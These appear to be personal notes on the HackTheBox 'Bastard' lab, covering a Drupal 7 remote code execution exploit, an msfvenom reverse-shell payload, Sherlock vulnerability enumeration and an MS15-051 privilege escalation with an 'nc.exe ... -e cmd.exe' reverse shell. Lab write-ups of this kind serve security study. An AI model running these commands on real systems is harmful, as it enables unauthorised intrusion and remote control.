On Bastard machine - HackTheBox

Sherlock: https://github.com/rasta-mouse/Sherlock?tab=readme-ov-file

## Gaining Access
- nmap
- port 80 is running drupal 7 means it can be vulnerable
- google drupal 7 exploit rce
- there are many options but drupalgeddon dreadloacked github is the correct here
- see the cve no and search for that exploit
- here also many options are available but the github of pimps is the correct one 
- copy the python code and paste it in a file drupal.py
- also install the pre reqs mentioned in the repo
- python3 exdrupal.py http://ip/ -c "whoami"
- python3 exdrupal.py http://ip/ -c 'systeminfo | findstr /B /C: "OS Name" /C:"OS Version" /C: "System Type"'
- new tab
- msfvenom -p windows/x64/shell_reverse_tcp LHOST=ip LPORT=443 -f exe > shell.exe
- python http send the find using certutil and paste in c:\temp
- nc -nvlp 443
- python3 exdrupal.py http://ip/ -c "c:\temp\shell.exe"
- shell recieved
- whoami

## Exploitation

- can also done through kernel exploit ms16-014
- but going through other method
- using sherlock
- locate sherlock.ps1
- nano sherlock.ps1
- at the en write the following as it is
- Find-AllVulns
- send it to the machine via python server and certutil
- and run
- this tells you that the machine can be vulnerable to any one of the following
- there are many options but the right one is ms15-051
- google ms15-051 exloit github 
- the right one is 
- ![[Pasted image 20250505235248.png]]
- use ms with kb .zip
- use ms15051x64
- transfer the file to windows
- send nc.exe
- send this msexploit
- ms15.exe "nc.exe kaliip 4444 -e cmd.exe"
- shell recieved
- whoami
